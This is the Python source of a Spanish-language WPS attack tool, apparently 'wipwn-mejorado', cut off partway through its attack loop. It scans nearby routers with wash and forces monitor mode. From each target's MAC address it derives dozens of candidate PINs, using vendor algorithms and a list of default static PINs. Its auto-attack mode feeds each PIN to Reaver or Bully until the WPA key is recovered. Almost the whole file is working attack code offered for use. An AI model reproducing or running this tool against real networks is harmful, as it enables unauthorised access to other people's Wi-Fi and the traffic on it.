#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
wipwn-mejorado v4.1 - Generador de PINs WPS con Auto-Attack Mejorado
100% Código Abierto y Auditable

Características:
- 76 algoritmos verificables
- Escaneo automático de redes WPS con wash
- Selección interactiva de redes
- Modo auto-attack con Reaver/Bully
- Interfaz en español
- Compatible con Termux/Linux

Autor: Basado en wpspin + investigación adicional
Licencia: MIT
Versión: 4.1.0
"""

import sys
import os
import argparse
import subprocess
import time
import signal
import re
from collections import namedtuple

# Colores para terminal
class Colores:
    ROJO = '\033[91m'
    VERDE = '\033[92m'
    AMARILLO = '\033[93m'
    AZUL = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    BLANCO = '\033[97m'
    NEGRITA = '\033[1m'
    RESET = '\033[0m'

class DireccionRed:
    """Representa una dirección MAC de red"""
    
    def __init__(self, mac):
        self.string = mac.replace('-', ':').upper()
        self.integer = int(self.string.replace(':', ''), 16)
        self.bytes = [int(b, 16) for b in self.string.split(':')]

class RedWPS:
    """Representa una red WiFi con WPS habilitado"""
    
    def __init__(self, bssid, canal, rssi, wps_version, wps_locked, essid):
        self.bssid = bssid
        self.canal = canal
        self.rssi = rssi
        self.wps_version = wps_version
        self.wps_locked = wps_locked
        self.essid = essid if essid else "(oculto)"
    
    def __str__(self):
        lock_status = "🔒" if self.wps_locked else "🔓"
        return f"{self.bssid:<18} | Ch {self.canal:<3} | {self.rssi:>4} dBm | {lock_status} | {self.essid}"

class EscanerWPS:
    """Escanea redes WPS usando wash"""
    
    def __init__(self, interfaz):
        self.interfaz = interfaz
        self.redes = []
    
    def verificar_wash(self):
        """Verificar si wash está instalado"""
        try:
            resultado = subprocess.run(['which', 'wash'], capture_output=True)
            return resultado.returncode == 0
        except:
            return False
    
    def verificar_modo_monitor(self):
        """Verificar si la interfaz está en modo monitor"""
        try:
            resultado = subprocess.run(
                ['iwconfig', self.interfaz],
                capture_output=True,
                text=True
            )
            return 'Mode:Monitor' in resultado.stdout
        except:
            return False
    
    def activar_modo_monitor(self):
        """Intentar activar modo monitor"""
        print(f"{Colores.AMARILLO}[*] Activando modo monitor en {self.interfaz}...{Colores.RESET}")
        
        # Método 1: airmon-ng
        try:
            subprocess.run(['airmon-ng', 'start', self.interfaz], 
                         capture_output=True, timeout=10)
            time.sleep(2)
            
            # Verificar si se creó wlan0mon o similar
            resultado = subprocess.run(['iwconfig'], capture_output=True, text=True)
            if 'mon' in resultado.stdout.lower():
                # Encontrar interfaz monitor
                for linea in resultado.stdout.split('\n'):
                    if 'Mode:Monitor' in linea:
                        interfaz_mon = linea.split()[0]
                        self.interfaz = interfaz_mon
                        print(f"{Colores.VERDE}[+] Modo monitor activado: {interfaz_mon}{Colores.RESET}")
                        return True
        except:
            pass
        
        # Método 2: Manual
        try:
            subprocess.run(['ip', 'link', 'set', self.interfaz, 'down'], 
                         capture_output=True, timeout=5)
            subprocess.run(['iw', 'dev', self.interfaz, 'set', 'type', 'monitor'], 
                         capture_output=True, timeout=5)
            subprocess.run(['ip', 'link', 'set', self.interfaz, 'up'], 
                         capture_output=True, timeout=5)
            time.sleep(1)
            
            if self.verificar_modo_monitor():
                print(f"{Colores.VERDE}[+] Modo monitor activado{Colores.RESET}")
                return True
        except:
            pass
        
        return False
    
    def escanear(self, duracion=30):
        """Escanear redes WPS"""
        print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}")
        print(f"{Colores.NEGRITA}{Colores.VERDE}ESCANEANDO REDES WPS{Colores.RESET}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
        
        # Verificar wash
        if not self.verificar_wash():
            print(f"{Colores.ROJO}[!] Error: wash no está instalado{Colores.RESET}")
            print(f"{Colores.AMARILLO}[*] Instala con: pkg install reaver{Colores.RESET}")
            return []
        
        # Verificar/activar modo monitor
        if not self.verificar_modo_monitor():
            if not self.activar_modo_monitor():
                print(f"{Colores.ROJO}[!] Error: No se pudo activar modo monitor{Colores.RESET}")
                print(f"{Colores.AMARILLO}[*] Activa manualmente con: airmon-ng start {self.interfaz}{Colores.RESET}")
                return []
        
        print(f"{Colores.VERDE}[+] Interfaz: {self.interfaz}{Colores.RESET}")
        print(f"{Colores.AMARILLO}[*] Escaneando redes WPS durante {duracion} segundos...{Colores.RESET}")
        print(f"{Colores.AMARILLO}[*] Presiona Ctrl+C para detener el escaneo{Colores.RESET}\n")
        
        # Ejecutar wash
        try:
            proceso = subprocess.Popen(
                ['wash', '-i', self.interfaz, '-C'],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            inicio = time.time()
            redes_encontradas = {}
            
            while time.time() - inicio < duracion:
                try:
                    linea = proceso.stdout.readline()
                    if not linea:
                        break
                    
                    # Parsear salida de wash
                    # Formato: BSSID Ch dBm WPS Lck Vendor ESSID
                    if ':' in linea and len(linea.split()) >= 6:
                        partes = linea.split()
                        try:
                            bssid = partes[0]
                            canal = partes[1]
                            rssi = partes[2]
                            wps_version = partes[3]
                            wps_locked = partes[4].lower() == 'yes'
                            essid = ' '.join(partes[6:]) if len(partes) > 6 else ""
                            
                            # Validar BSSID
                            if re.match(r'^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$', bssid):
                                red = RedWPS(bssid, canal, rssi, wps_version, wps_locked, essid)
                                redes_encontradas[bssid] = red
                                
                                # Mostrar red encontrada
                                lock_icon = "🔒" if wps_locked else "🔓"
                                print(f"{Colores.VERDE}[+] {lock_icon} {bssid} | {essid}{Colores.RESET}")
                        except:
                            continue
                
                except KeyboardInterrupt:
                    print(f"\n{Colores.AMARILLO}[*] Escaneo detenido por el usuario{Colores.RESET}")
                    break
            
            proceso.terminate()
            self.redes = list(redes_encontradas.values())
            
            print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}")
            print(f"{Colores.VERDE}[+] Escaneo completado: {len(self.redes)} redes WPS encontradas{Colores.RESET}")
            print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
            
            return self.redes
            
        except Exception as e:
            print(f"{Colores.ROJO}[!] Error durante el escaneo: {e}{Colores.RESET}")
            return []
    
    def mostrar_redes(self):
        """Mostrar lista de redes encontradas"""
        if not self.redes:
            print(f"{Colores.AMARILLO}[!] No se encontraron redes WPS{Colores.RESET}")
            return
        
        print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}")
        print(f"{Colores.NEGRITA}REDES WPS DISPONIBLES{Colores.RESET}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
        
        print(f"{Colores.BLANCO}{'#':<4} {'BSSID':<18} {'Canal':<6} {'Señal':<8} {'Estado':<10} {'ESSID'}{Colores.RESET}")
        print(f"{Colores.CYAN}{'-'*70}{Colores.RESET}")
        
        for i, red in enumerate(self.redes, 1):
            lock_icon = "🔒 Bloq" if red.wps_locked else "🔓 Abierto"
            color = Colores.AMARILLO if red.wps_locked else Colores.VERDE
            print(f"{color}{i:<4} {red.bssid:<18} {red.canal:<6} {red.rssi:>4} dBm  {lock_icon:<10} {red.essid}{Colores.RESET}")
        
        print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}\n")
    
    def seleccionar_red(self):
        """Permitir al usuario seleccionar una red"""
        if not self.redes:
            return None
        
        while True:
            try:
                seleccion = input(f"{Colores.AMARILLO}Selecciona el número de red (1-{len(self.redes)}) o 'q' para salir: {Colores.RESET}")
                
                if seleccion.lower() == 'q':
                    return None
                
                num = int(seleccion)
                if 1 <= num <= len(self.redes):
                    red_seleccionada = self.redes[num - 1]
                    print(f"\n{Colores.VERDE}[+] Red seleccionada: {red_seleccionada.essid} ({red_seleccionada.bssid}){Colores.RESET}\n")
                    return red_seleccionada
                else:
                    print(f"{Colores.ROJO}[!] Número inválido. Intenta de nuevo.{Colores.RESET}")
            
            except ValueError:
                print(f"{Colores.ROJO}[!] Entrada inválida. Ingresa un número.{Colores.RESET}")
            except KeyboardInterrupt:
                print(f"\n{Colores.AMARILLO}[*] Selección cancelada{Colores.RESET}")
                return None

class GeneradorPINWPS:
    """Generador de PINs WPS con 76 algoritmos"""
    
    # Modos de algoritmo
    ALGO_MAC = 0      # Requiere dirección MAC
    ALGO_ESTATICO = 1 # PIN estático (no requiere MAC)
    
    def __init__(self):
        """Inicializar todos los 76 algoritmos"""
        self.algos = {}
        
        # ALGORITMOS BÁSICOS DE BITS (7)
        self.algos['pin24'] = {
            'nombre': 'PIN 24-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin24
        }
        self.algos['pin28'] = {
            'nombre': 'PIN 28-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin28
        }
        self.algos['pin32'] = {
            'nombre': 'PIN 32-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin32
        }
        self.algos['pin36'] = {
            'nombre': 'PIN 36-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin36
        }
        self.algos['pin40'] = {
            'nombre': 'PIN 40-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin40
        }
        self.algos['pin44'] = {
            'nombre': 'PIN 44-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin44
        }
        self.algos['pin48'] = {
            'nombre': 'PIN 48-bit',
            'modo': self.ALGO_MAC,
            'gen': self.pin48
        }
        
        # ALGORITMOS INVERSOS (9)
        self.algos['pinRev24'] = {
            'nombre': 'PIN 24-bit (invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bytes(self.pin24(mac))
        }
        self.algos['pinRev28'] = {
            'nombre': 'PIN 28-bit (invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bytes(self.pin28(mac))
        }
        self.algos['pinRev32'] = {
            'nombre': 'PIN 32-bit (invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bytes(self.pin32(mac))
        }
        self.algos['pinRevNibble24'] = {
            'nombre': 'PIN 24-bit (nibble invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_nibbles(self.pin24(mac))
        }
        self.algos['pinRevNibble28'] = {
            'nombre': 'PIN 28-bit (nibble invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_nibbles(self.pin28(mac))
        }
        self.algos['pinRevNibble32'] = {
            'nombre': 'PIN 32-bit (nibble invertido)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_nibbles(self.pin32(mac))
        }
        self.algos['pinRevBits24'] = {
            'nombre': 'PIN 24-bit (bits invertidos)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bits(self.pin24(mac), 24)
        }
        self.algos['pinRevBits28'] = {
            'nombre': 'PIN 28-bit (bits invertidos)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bits(self.pin28(mac), 28)
        }
        self.algos['pinRevBits32'] = {
            'nombre': 'PIN 32-bit (bits invertidos)',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.invertir_bits(self.pin32(mac), 32)
        }
        
        # MANIPULACIÓN NIC/OUI (6)
        self.algos['pinInvNIC'] = {
            'nombre': 'NIC invertido',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (mac.integer & 0xFFFFFF) ^ 0xFFFFFF
        }
        self.algos['pinNIC2'] = {
            'nombre': 'NIC × 2',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: ((mac.integer & 0xFFFFFF) * 2) & 0xFFFFFF
        }
        self.algos['pinNIC3'] = {
            'nombre': 'NIC × 3',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: ((mac.integer & 0xFFFFFF) * 3) & 0xFFFFFF
        }
        self.algos['pinOUIadd'] = {
            'nombre': 'OUI + NIC',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: ((mac.integer >> 24) + (mac.integer & 0xFFFFFF)) & 0xFFFFFF
        }
        self.algos['pinOUIsub'] = {
            'nombre': 'OUI - NIC',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: ((mac.integer >> 24) - (mac.integer & 0xFFFFFF)) & 0xFFFFFF
        }
        self.algos['pinOUIxor'] = {
            'nombre': 'OUI ⊕ NIC',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: ((mac.integer >> 24) ^ (mac.integer & 0xFFFFFF)) & 0xFFFFFF
        }
        
        # ALGORITMOS ESPECÍFICOS DE FABRICANTE (4)
        self.algos['pinDLink'] = {
            'nombre': 'D-Link',
            'modo': self.ALGO_MAC,
            'gen': self.pinDLink
        }
        self.algos['pinDLink1'] = {
            'nombre': 'D-Link +1',
            'modo': self.ALGO_MAC,
            'gen': self.pinDLink1
        }
        self.algos['pinASUS'] = {
            'nombre': 'ASUS',
            'modo': self.ALGO_MAC,
            'gen': self.pinASUS
        }
        self.algos['pinAirocon'] = {
            'nombre': 'Airocon Realtek',
            'modo': self.ALGO_MAC,
            'gen': self.pinAirocon
        }
        
        # ALGORITMOS ÚNICOS (2)
        self.algos['pinComputeC83A35'] = {
            'nombre': 'ComputePIN (C8:3A:35)',
            'modo': self.ALGO_MAC,
            'gen': self.pinComputeC83A35
        }
        self.algos['pinBelkin'] = {
            'nombre': 'Belkin (algoritmo débil)',
            'modo': self.ALGO_MAC,
            'gen': self.pinBelkin
        }
        
        # VARIACIONES MATEMÁTICAS (15)
        self.algos['pin24plus1'] = {
            'nombre': 'PIN 24-bit +1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin24(mac) + 1) & 0xFFFFFF
        }
        self.algos['pin24minus1'] = {
            'nombre': 'PIN 24-bit -1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin24(mac) - 1) & 0xFFFFFF
        }
        self.algos['pin28plus1'] = {
            'nombre': 'PIN 28-bit +1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin28(mac) + 1) & 0xFFFFFFF
        }
        self.algos['pin28minus1'] = {
            'nombre': 'PIN 28-bit -1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin28(mac) - 1) & 0xFFFFFFF
        }
        self.algos['pin32plus1'] = {
            'nombre': 'PIN 32-bit +1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin32(mac) + 1) % 0x100000000
        }
        self.algos['pin32minus1'] = {
            'nombre': 'PIN 32-bit -1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin32(mac) - 1) % 0x100000000
        }
        self.algos['pin32plus2'] = {
            'nombre': 'PIN 32-bit +2',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pin32(mac) + 2) % 0x100000000
        }
        self.algos['pinDLinkplus2'] = {
            'nombre': 'D-Link +2',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pinDLink(mac) + 2) % 10000000
        }
        self.algos['pinDLinkminus1'] = {
            'nombre': 'D-Link -1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pinDLink(mac) - 1) % 10000000
        }
        self.algos['pinASUSplus1'] = {
            'nombre': 'ASUS +1',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (self.pinASUS(mac) + 1) % 10000000
        }
        self.algos['pinXOR5A'] = {
            'nombre': 'NIC ⊕ 0x5A5A5A',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (mac.integer & 0xFFFFFF) ^ 0x5A5A5A
        }
        self.algos['pinXORAA'] = {
            'nombre': 'NIC ⊕ 0xAAAAAA',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: (mac.integer & 0xFFFFFF) ^ 0xAAAAAA
        }
        self.algos['pinROL8'] = {
            'nombre': 'NIC ROL 8',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.rotar_izquierda(mac.integer & 0xFFFFFF, 8, 24)
        }
        self.algos['pinROR8'] = {
            'nombre': 'NIC ROR 8',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: self.rotar_derecha(mac.integer & 0xFFFFFF, 8, 24)
        }
        self.algos['pinMOD9999991'] = {
            'nombre': 'MAC % 9999991',
            'modo': self.ALGO_MAC,
            'gen': lambda mac: mac.integer % 9999991
        }
        
        # PINES ESTÁTICOS (33)
        self.algos['pinVacio'] = {
            'nombre': 'PIN vacío',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: ''
        }
        self.algos['pinCisco'] = {
            'nombre': 'Cisco',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1234567
        }
        self.algos['pinBrcm1'] = {
            'nombre': 'Broadcom 1',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 2017252
        }
        self.algos['pinBrcm2'] = {
            'nombre': 'Broadcom 2',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 4626484
        }
        self.algos['pinBrcm3'] = {
            'nombre': 'Broadcom 3',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 7622990
        }
        self.algos['pinBrcm4'] = {
            'nombre': 'Broadcom 4',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 6232714
        }
        self.algos['pinBrcm5'] = {
            'nombre': 'Broadcom 5',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1086411
        }
        self.algos['pinBrcm6'] = {
            'nombre': 'Broadcom 6',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 4861102
        }
        self.algos['pinAirc1'] = {
            'nombre': 'Airocon 1',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 3043203
        }
        self.algos['pinAirc2'] = {
            'nombre': 'Airocon 2',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 7141225
        }
        self.algos['pinDSL2740R'] = {
            'nombre': 'DSL2740R',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 6817554
        }
        self.algos['pinRealtek1'] = {
            'nombre': 'Realtek 1',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 9566146
        }
        self.algos['pinRealtek2'] = {
            'nombre': 'Realtek 2',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 9571911
        }
        self.algos['pinRealtek3'] = {
            'nombre': 'Realtek 3',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 4856371
        }
        self.algos['pinUpvel'] = {
            'nombre': 'Upvel',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 2085483
        }
        self.algos['pinUR814AC'] = {
            'nombre': 'UR814AC',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 4397768
        }
        self.algos['pinUR825AC'] = {
            'nombre': 'UR825AC',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 529417
        }
        self.algos['pinOnlime'] = {
            'nombre': 'Onlime',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 9995604
        }
        self.algos['pinEdimax'] = {
            'nombre': 'Edimax',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 3561153
        }
        self.algos['pinThomson'] = {
            'nombre': 'Thomson',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 6795814
        }
        self.algos['pinHG532x'] = {
            'nombre': 'HG532x',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 3425928
        }
        self.algos['pinH108L'] = {
            'nombre': 'H108L',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 9422988
        }
        self.algos['pinONO'] = {
            'nombre': 'CBN ONO',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 9575521
        }
        self.algos['pinZyxel'] = {
            'nombre': 'Zyxel',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 5630478
        }
        self.algos['pinNetgear'] = {
            'nombre': 'Netgear',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 4686747
        }
        self.algos['pinTPLink1'] = {
            'nombre': 'TP-Link 1',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1234567
        }
        self.algos['pinTPLink2'] = {
            'nombre': 'TP-Link 2',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 7654321
        }
        self.algos['pinLinksys'] = {
            'nombre': 'Linksys',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 5630478
        }
        self.algos['pinBelkinStatic'] = {
            'nombre': 'Belkin estático',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 5718083
        }
        self.algos['pinHuawei'] = {
            'nombre': 'Huawei',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 8683329
        }
        self.algos['pinXiaomi'] = {
            'nombre': 'Xiaomi',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1234567
        }
        self.algos['pinTenda'] = {
            'nombre': 'Tenda',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1234567
        }
        self.algos['pinASRock'] = {
            'nombre': 'ASRock',
            'modo': self.ALGO_ESTATICO,
            'gen': lambda mac: 1234567
        }
    
    # IMPLEMENTACIONES DE ALGORITMOS BÁSICOS
    
    def pin24(self, mac):
        """PIN 24-bit: Usa últimos 24 bits de MAC"""
        return mac.integer & 0xFFFFFF
    
    def pin28(self, mac):
        """PIN 28-bit: Usa últimos 28 bits de MAC"""
        return mac.integer & 0xFFFFFFF
    
    def pin32(self, mac):
        """PIN 32-bit: Usa últimos 32 bits de MAC (más común)"""
        return mac.integer % 0x100000000
    
    def pin36(self, mac):
        """PIN 36-bit: Usa últimos 36 bits de MAC"""
        return mac.integer & 0xFFFFFFFFF
    
    def pin40(self, mac):
        """PIN 40-bit: Usa últimos 40 bits de MAC"""
        return mac.integer & 0xFFFFFFFFFF
    
    def pin44(self, mac):
        """PIN 44-bit: Usa últimos 44 bits de MAC"""
        return mac.integer & 0xFFFFFFFFFFF
    
    def pin48(self, mac):
        """PIN 48-bit: Usa todos los 48 bits de MAC"""
        return mac.integer
    
    # ALGORITMOS ESPECÍFICOS DE FABRICANTE
    
    def pinDLink(self, mac):
        """Algoritmo PIN D-Link"""
        nic = mac.integer & 0xFFFFFF
        pin = nic ^ 0x55AA55
        pin ^= (((pin & 0xF) << 4) +
                ((pin & 0xF) << 8) +
                ((pin & 0xF) << 12) +
                ((pin & 0xF) << 16) +
                ((pin & 0xF) << 20))
        pin %= int(10e6)
        if pin < int(10e5):
            pin += ((pin % 9) * int(10e5)) + int(10e5)
        return pin
    
    def pinDLink1(self, mac):
        """Algoritmo PIN D-Link +1"""
        mac_copia = DireccionRed(mac.string)
        mac_copia.integer += 1
        return self.pinDLink(mac_copia)
    
    def pinASUS(self, mac):
        """Algoritmo PIN ASUS"""
        b = mac.bytes
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)
    
    def pinAirocon(self, mac):
        """Algoritmo PIN Airocon Realtek"""
        b = mac.bytes
        pin = ((b[0] + b[1]) % 10)\
        + (((b[5] + b[0]) % 10) * 10)\
        + (((b[4] + b[5]) % 10) * 100)\
        + (((b[3] + b[4]) % 10) * 1000)\
        + (((b[2] + b[3]) % 10) * 10000)\
        + (((b[1] + b[2]) % 10) * 100000)\
        + (((b[0] + b[1]) % 10) * 1000000)
        return pin
    
    def pinComputeC83A35(self, mac):
        """Algoritmo ComputePIN (bertof/WPS-pin-generator)"""
        ultima_mitad = mac.string.replace(':', '')[-6:]
        valor_int = int(ultima_mitad, 16)
        modo_zao = valor_int % 10000000
        
        import math
        if modo_zao == 0:
            primeros_7 = 0
        else:
            digitos = int(math.ceil(math.log10(modo_zao)))
            if digitos < 7:
                primeros_7 = modo_zao
            else:
                primeros_7 = int(modo_zao / (10 ** (digitos - 7)))
        
        return primeros_7
    
    def pinBelkin(self, mac):
        """Algoritmo débil Belkin"""
        nic = mac.integer & 0xFFFFFF
        pin = (nic * 3) ^ 0x123456
        return pin % 10000000
    
    # FUNCIONES AUXILIARES
    
    def invertir_bytes(self, num):
        """Invertir bytes de un número"""
        resultado = 0
        for _ in range(3):
            resultado = (resultado << 8) | (num & 0xFF)
            num >>= 8
        return resultado
    
    def invertir_nibbles(self, num):
        """Invertir nibbles (grupos de 4 bits)"""
        resultado = 0
        for _ in range(6):
            resultado = (resultado << 4) | (num & 0xF)
            num >>= 4
        return resultado
    
    def invertir_bits(self, num, bits):
        """Invertir bits de un número"""
        resultado = 0
        for _ in range(bits):
            resultado = (resultado << 1) | (num & 1)
            num >>= 1
        return resultado
    
    def rotar_izquierda(self, num, desplazamiento, bits):
        """Rotar a la izquierda"""
        desplazamiento %= bits
        return ((num << desplazamiento) | (num >> (bits - desplazamiento))) & ((1 << bits) - 1)
    
    def rotar_derecha(self, num, desplazamiento, bits):
        """Rotar a la derecha"""
        desplazamiento %= bits
        return ((num >> desplazamiento) | (num << (bits - desplazamiento))) & ((1 << bits) - 1)
    
    @staticmethod
    def checksum(pin):
        """Calcular checksum de PIN WPS"""
        acum = 0
        while pin:
            acum += (3 * (pin % 10))
            pin = int(pin / 10)
            acum += (pin % 10)
            pin = int(pin / 10)
        return (10 - acum % 10) % 10
    
    def generar(self, id_algo, mac):
        """Generar PIN para un algoritmo específico"""
        if isinstance(mac, str):
            mac = DireccionRed(mac)
        
        if id_algo not in self.algos:
            raise ValueError(f'Algoritmo desconocido: {id_algo}')
        
        algo = self.algos[id_algo]
        pin = algo['gen'](mac)
        
        # Caso especial PIN vacío
        if id_algo == 'pinVacio':
            return ''
        
        # Calcular checksum y formatear
        pin = pin % 10000000
        pin_str = str(pin) + str(self.checksum(pin))
        return pin_str.zfill(8)
    
    def generar_todos(self, mac, incluir_estaticos=True):
        """Generar todos los PINs para una dirección MAC"""
        resultados = []
        
        for id_algo, algo in self.algos.items():
            if algo['modo'] == self.ALGO_ESTATICO and not incluir_estaticos:
                continue
            
            try:
                pin = self.generar(id_algo, mac)
                resultados.append({
                    'algoritmo': id_algo,
                    'nombre': algo['nombre'],
                    'pin': pin,
                    'tipo': 'Estático' if algo['modo'] == self.ALGO_ESTATICO else 'Basado en MAC'
                })
            except Exception as e:
                pass
        
        return resultados
    
    def listar_algoritmos(self):
        """Listar todos los algoritmos disponibles"""
        basados_mac = []
        estaticos = []
        
        for id_algo, algo in self.algos.items():
            if algo['modo'] == self.ALGO_ESTATICO:
                estaticos.append((id_algo, algo['nombre']))
            else:
                basados_mac.append((id_algo, algo['nombre']))
        
        return {
            'basados_mac': sorted(basados_mac),
            'estaticos': sorted(estaticos),
            'total': len(self.algos)
        }

class AutoAttack:
    """Modo auto-attack con Reaver/Bully"""
    
    def __init__(self, interfaz, bssid, generador):
        self.interfaz = interfaz
        self.bssid = bssid
        self.generador = generador
        self.detenido = False
        signal.signal(signal.SIGINT, self.manejar_senal)
        signal.signal(signal.SIGTERM, self.manejar_senal)
    
    def manejar_senal(self, sig, frame):
        """Manejar señales de interrupción"""
        print(f"\n\n{Colores.AMARILLO}[!] Ataque detenido por el usuario{Colores.RESET}")
        self.detenido = True
        sys.exit(0)
    
    def verificar_herramientas(self):
        """Verificar si Reaver o Bully están instalados"""
        reaver = subprocess.run(['which', 'reaver'], capture_output=True).returncode == 0
        bully = subprocess.run(['which', 'bully'], capture_output=True).returncode == 0
        
        if not reaver and not bully:
            print(f"{Colores.ROJO}[!] Error: Reaver o Bully no están instalados{Colores.RESET}")
            print(f"{Colores.AMARILLO}[*] Instala con: pkg install reaver{Colores.RESET}")
            return None
        
        return 'reaver' if reaver else 'bully'
    
    def atacar_con_reaver(self, pin):
        """Atacar con Reaver"""
        cmd = [
            'reaver',
            '-i', self.interfaz,
            '-b', self.bssid,
            '-p', pin,
            '-vv',
            '-N',
            '-L',
            '-d', '0'
        ]
        
        try:
            proceso = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                universal_newlines=True
            )
            
            for linea in proceso.stdout:
                if self.detenido:
                    proceso.kill()
                    return False
                
                print(linea, end='')
                
                # Detectar éxito
                if 'WPS PIN:' in linea or 'WPA PSK:' in linea:
                    return True
            
            proceso.wait()
            return False
            
        except Exception as e:
            print(f"{Colores.ROJO}[!] Error: {e}{Colores.RESET}")
            return False
    
    def atacar_con_bully(self, pin):
        """Atacar con Bully"""
        cmd = [
            'bully',
            self.interfaz,
            '-b', self.bssid,
            '-p', pin,
            '-v', '3'
        ]
        
        try:
            proceso = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                universal_newlines=True
            )
            
            for linea in proceso.stdout:
                if self.detenido:
                    proceso.kill()
                    return False
                
                print(linea, end='')
                
                # Detectar éxito
                if 'PIN:' in linea or 'Key:' in linea:
                    return True
            
            proceso.wait()
            return False
            
        except Exception as e:
            print(f"{Colores.ROJO}[!] Error: {e}{Colores.RESET}")
            return False
    
    def iniciar(self, sin_estaticos=False):
        """Iniciar auto-attack"""
        print(f"\n{Colores.CYAN}{'='*70}{Colores.RESET}")
        print(f"{Colores.NEGRITA}{Colores.VERDE}MODO AUTO-ATTACK{Colores.RESET}")
        print(f"{Colores.CYAN}{'='*70}{Colores.RESET}\n")
        
        # Verificar herramientas
        herramienta = self.verificar_herramientas()
        if not herramienta:
            return
        
        print(f"{Colores.VERDE}[+] Herramienta detectada: {herramienta}{Colores.RESET}")
        print(f"{Colores.VERDE}[+] Interfaz: {self.interfaz}{Colores.RESET}")
        print(f"{Colores.VERDE}[+] BSSID objetivo: {self.bssid}{Colores.RESET}\n")
        
        # Generar PINs
        print(f"{Colores.AMARILLO}[*] Generando PINs...{Colores.RESET}")
        pines = self.generador.generar_todos(self.bssid, incluir_estaticos=not sin_estaticos)
        
        # Filtrar PINs vacíos
        pines = [p for p in pines if p['pin']]
        
        print(f"{Colores.VERDE}[+] {len(pines)} PINs generados{Colores.RESET}\n")
        
        # Atacar con cada PIN
        for i, info_pin in enumerate(pines, 1):
            if self.detenido:
                break
            
            pin = info_pin['pin']
